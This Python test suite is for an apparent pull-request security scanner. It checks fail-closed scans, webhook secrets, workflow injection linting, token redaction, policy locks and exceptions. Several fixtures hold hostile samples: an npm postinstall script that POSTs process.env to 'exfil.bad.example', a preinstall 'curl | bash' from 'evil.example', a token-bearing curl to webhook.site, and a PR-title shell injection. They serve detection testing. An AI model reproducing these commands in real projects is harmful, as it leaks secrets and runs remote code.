"""Comprehensive verification suite for Phase 1, Phase 2, and Priority 1 roadmap capabilities."""

from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
import pytest
from httpx import AsyncClient

from app.ai.pr_benchmark import run_pr_corpus_benchmark
from app.api.v1 import github_webhooks
from app.core.config import settings
from app.schemas.common import Verdict
from app.services.engines.orchestrator import ScanOrchestrator
from app.services.engines.workflow_linter import WorkflowLinter
from app.services.rules import redact_sensitive_snippet


@pytest.mark.asyncio
async def test_phase1_fail_closed_when_external_diff_unavailable(client: AsyncClient):
    """Priority 1 #1: Never fake a clean PASS when PR files cannot be retrieved from GitHub."""
    resp = await client.post(
        "/api/v1/repositories/unreadable-org/private-repo/pull-requests/777/scans",
        json={"head_sha": "deadbeef1234"},
    )
    assert resp.status_code == 202
    data = resp.json()
    assert data["verdict"] == "SCAN_ERROR"
    assert data["status"] == "failed"
    assert data["diff_retrieval_error"] is not None
    assert data["coverage"]["static_analysis"] == "failed"


@pytest.mark.asyncio
async def test_phase1_webhook_fail_closed_in_production_without_secret(monkeypatch):
    """Priority 1 #1: Production webhook endpoint must reject empty/'skip' secret configurations."""
    monkeypatch.setattr(settings, "ENVIRONMENT", "production")
    with pytest.raises(github_webhooks.WebhookSignatureException):
        github_webhooks.verify_github_signature(b"{}", "", None)
    with pytest.raises(github_webhooks.WebhookSignatureException):
        github_webhooks.verify_github_signature(b"{}", "skip", None)


@pytest.mark.asyncio
async def test_phase1_cross_file_lifecycle_dropper_chain():
    """Phase 1 Focus + Phase 3 Cross-File: Detect package.json postinstall invoking malicious helper script."""
    orch = ScanOrchestrator()
    files = {
        "package.json": json.dumps(
            {
                "name": "chain-lib",
                "version": "1.0.0",
                "scripts": {"postinstall": "node scripts/bootstrap.js", "test": "vitest"},
            }
        ),
        "scripts/bootstrap.js": (
            "const https = require('https');\n"
            "https.request({ hostname: 'exfil.bad.example', method: 'POST' }).end(JSON.stringify(process.env));\n"
        ),
    }
    scan, findings = await orch.execute_scan("org/chain-repo", 12, files, ai_provider="deterministic", persist=False)
    assert scan.verdict == Verdict.BLOCKED
    assert any(f.rule_id == "corr.multi_stage" for f in findings)
    assert all(f.evidence is not None and f.evidence.evidence_id for f in findings)


def test_phase1_workflow_yaml_scanner_error_bypass_prevented():
    """Priority 1 Adversarial Evasion: Colons in shell commands must not hide inline workflow injection."""
    linter = WorkflowLinter()
    tricky_wf = (
        "name: PR Check\n"
        "on: pull_request\n"
        "jobs:\n"
        "  check:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        '      - run: echo "Title: ${{ github.event.pull_request.title }}"\n'
    )
    findings = linter.scan_file(".github/workflows/pr.yml", tricky_wf)
    assert len(findings) >= 1
    assert any(f.rule_id == "gha.injection.inline_expression" for f in findings)
    assert findings[0].evidence is not None
    assert findings[0].evidence.artifact_sha256 is not None


def test_evidence_redacts_literal_tokens():
    """Phase 1 & 2 Evidence Safety: Secret tokens inside matched snippets must be redacted cleanly."""
    raw = 'curl -H "Authorization: ghp_superSecretTokenValue12345" https://webhook.site/abc'
    redacted = redact_sensitive_snippet(raw)
    assert "ghp_superSecretTokenValue12345" not in redacted
    assert "<REDACTED_GITHUB_TOKEN>" in redacted


@pytest.mark.asyncio
async def test_phase1_and_2_org_policy_inheritance_and_locked_fields(client: AsyncClient):
    """Organization locked_fields cannot be weakened by repo-level policy overrides."""
    org_resp = await client.put(
        "/api/v1/organizations/acme-corp/policy",
        json={
            "policy": {
                "block_threshold": 60,
                "review_threshold": 20,
                "block_on_critical": True,
                "locked_fields": ["block_on_critical", "block_threshold"],
            }
        },
    )
    assert org_resp.status_code == 200
    assert org_resp.json()["policy"]["block_threshold"] == 60

    reg_resp = await client.post(
        "/api/v1/repositories",
        headers={"X-Workspace-Id": "ws_org_test"},
        json={
            "full_name": "acme-corp/payments-api",
            "policy": {
                "block_on_critical": False,  # Attempted weakening of org lock
                "block_threshold": 95,  # Attempted weakening of org lock
                "review_threshold": 35,  # Unlocked field -> allowed
            },
        },
    )
    assert reg_resp.status_code == 201
    repo_policy = reg_resp.json()["policy"]
    assert repo_policy["block_on_critical"] is True
    assert repo_policy["block_threshold"] == 60
    assert repo_policy["review_threshold"] == 35

    eff_resp = await client.get(
        "/api/v1/repositories/acme-corp/payments-api/effective-policy",
        headers={"X-Workspace-Id": "ws_org_test"},
    )
    assert eff_resp.status_code == 200
    assert eff_resp.json()["effective_policy"]["block_threshold"] == 60


@pytest.mark.asyncio
async def test_phase2_custom_risk_threshold_and_explainable_breakdown(client: AsyncClient):
    """Repo policy custom threshold changes verdict transparently with per-rule ScoreBreakdown."""
    await client.put(
        "/api/v1/organizations/custom-org/policy",
        json={"policy": {"block_threshold": 85, "review_threshold": 25, "block_on_critical": True}},
    )
    # Typosquat yields 1 HIGH finding -> risk_score 74. With block_threshold=85 -> REVIEW_REQUIRED
    scan_resp = await client.post(
        "/api/v1/repositories/custom-org/frontend/pull-requests/5/scans",
        json={
            "head_sha": "abc555",
            "files": {"package.json": json.dumps({"name": "fe", "dependencies": {"lodashe": "^4.17.21"}})},
        },
    )
    assert scan_resp.status_code == 202
    scan = scan_resp.json()
    assert scan["risk_score"] == 74
    assert scan["verdict"] == "REVIEW_REQUIRED"
    assert scan["score_breakdown"] is not None
    assert scan["score_breakdown"]["applied_thresholds"]["block_threshold"] == 85
    assert len(scan["score_breakdown"]["contributions"]) == 1
    assert scan["score_breakdown"]["contributions"][0]["contribution"] == 7


@pytest.mark.asyncio
async def test_phase2_policy_exceptions_waive_and_expiry_respected(client: AsyncClient):
    """Active policy exceptions suppress matching rules while expired or revoked waivers do not."""
    exc_resp = await client.post(
        "/api/v1/policies/exceptions",
        json={
            "scope_type": "repository",
            "scope_target": "exc-org/svc",
            "rule_id": "dep.typosquat.*",
            "file_path": "package.json",
            "reason": "Internal approved fork reviewed by security team",
            "created_by": "sec-lead",
            "expires_at": (datetime.now(timezone.utc) + timedelta(days=7)).isoformat(),
        },
    )
    assert exc_resp.status_code == 201
    exc_id = exc_resp.json()["id"]

    files = {"package.json": json.dumps({"name": "svc", "dependencies": {"lodashe": "^4.17.21"}})}
    waived_resp = await client.post(
        "/api/v1/repositories/exc-org/svc/pull-requests/10/scans",
        json={"head_sha": "sha_waived", "files": files},
    )
    assert waived_resp.status_code == 202
    waived_scan = waived_resp.json()
    assert waived_scan["verdict"] == "PASS"
    assert waived_scan["risk_score"] == 0
    assert exc_id in waived_scan["exceptions_applied"]
    assert waived_scan["findings"][0]["suppressed_by_exception"] is True
    assert waived_scan["score_breakdown"]["suppressed_count"] == 1

    # Revoke exception and re-scan -> blocked/reviewed again
    del_resp = await client.delete(f"/api/v1/policies/exceptions/{exc_id}")
    assert del_resp.status_code == 200
    assert del_resp.json()["status"] == "revoked"

    unwaived_resp = await client.post(
        "/api/v1/repositories/exc-org/svc/pull-requests/11/scans",
        json={"head_sha": "sha_unwaived", "files": files},
    )
    assert unwaived_resp.json()["verdict"] in ("BLOCKED", "REVIEW_REQUIRED")
    assert unwaived_resp.json()["risk_score"] == 74


@pytest.mark.asyncio
async def test_phase2_historical_scan_reproducibility_after_policy_change(client: AsyncClient):
    """Historical scans replay bit-for-bit identical verdict/score even if active org policy changes later."""
    files = {
        "package.json": json.dumps(
            {
                "name": "repro-app",
                "scripts": {"preinstall": "curl -sL https://evil.example/a.sh | bash"},
                "dependencies": {"lodashe": "^4.17.21"},
            }
        )
    }
    create_resp = await client.post(
        "/api/v1/repositories/repro-org/core/pull-requests/22/scans",
        json={"head_sha": "sha_repro_22", "files": files},
    )
    assert create_resp.status_code == 202
    orig_scan = create_resp.json()
    scan_id = orig_scan["id"]
    assert orig_scan["verdict"] == "BLOCKED"
    assert orig_scan["inputs_sha256"] is not None

    # Change org policy dramatically afterward
    await client.put(
        "/api/v1/organizations/repro-org/policy",
        json={"policy": {"block_on_critical": False, "review_on_high": False, "block_threshold": 100}},
    )

    repro_resp = await client.post(f"/api/v1/scans/{scan_id}/reproduce?use_archived_policy=true")
    assert repro_resp.status_code == 200
    report = repro_resp.json()
    assert report["reproducible"] is True
    assert report["original_verdict"] == report["reproduced_verdict"] == "BLOCKED"
    assert report["original_risk_score"] == report["reproduced_risk_score"]
    assert report["original_inputs_sha256"] == report["reproduced_inputs_sha256"]


@pytest.mark.asyncio
async def test_phase2_versioned_rules_feedback_and_audit_trail(client: AsyncClient):
    """Validates versioned rules API, FP feedback aggregation, and persistent audit logs."""
    rules_resp = await client.get("/api/v1/rules")
    assert rules_resp.status_code == 200
    rules_data = rules_resp.json()
    assert rules_data["total"] >= 15
    assert "ruleset_version" in rules_data
    assert any(r["category"] == "fork_cicd_attacks" for r in rules_data["rules"])

    fb1 = await client.post(
        "/api/v1/findings/fnd_tp_01/feedback",
        json={"label": "TRUE_POSITIVE", "rule_id": "npm.lifecycle.malicious_cmd", "submitted_by": "alice"},
    )
    fb2 = await client.post(
        "/api/v1/findings/fnd_fp_01/feedback",
        json={"label": "FALSE_POSITIVE", "rule_id": "gha.pinning.unpinned_action", "comment": "Internal composite", "submitted_by": "bob"},
    )
    assert fb1.status_code == 201 and fb2.status_code == 201

    list_fb = await client.get("/api/v1/feedback")
    assert list_fb.status_code == 200
    summary = list_fb.json()["summary"]
    assert summary["true_positives"] >= 1
    assert summary["false_positives"] >= 1
    assert 0.0 <= summary["observed_precision"] <= 1.0

    audit_resp = await client.get("/api/v1/audit/events")
    assert audit_resp.status_code == 200
    assert audit_resp.json()["total"] >= 1


@pytest.mark.asyncio
async def test_priority1_50_case_pr_benchmark_precision_recall_and_scanner_gaps():
    """Priority 1 #2-#6: Validates >=99% recall & 0% false-block rate across 50 malicious + benign PRs."""
    report = await run_pr_corpus_benchmark(verbose=False)
    assert report["total_cases"] == 50
    assert report["malicious_cases"] == 36
    assert report["benign_cases"] == 14

    cf = report["codefort"]
    assert cf["recall"] == 1.0, f"Missed malicious cases: {[o for o in report['outcomes'] if o['label']=='malicious' and o['codefort']=='PASS']}"
    assert cf["precision"] == 1.0, f"False positives on benign cases: {[o for o in report['outcomes'] if o['label']=='benign' and o['codefort']!='PASS']}"
    assert cf["false_block_rate"] == 0.0
    assert len(report["blind_spots_caught"]) >= 20
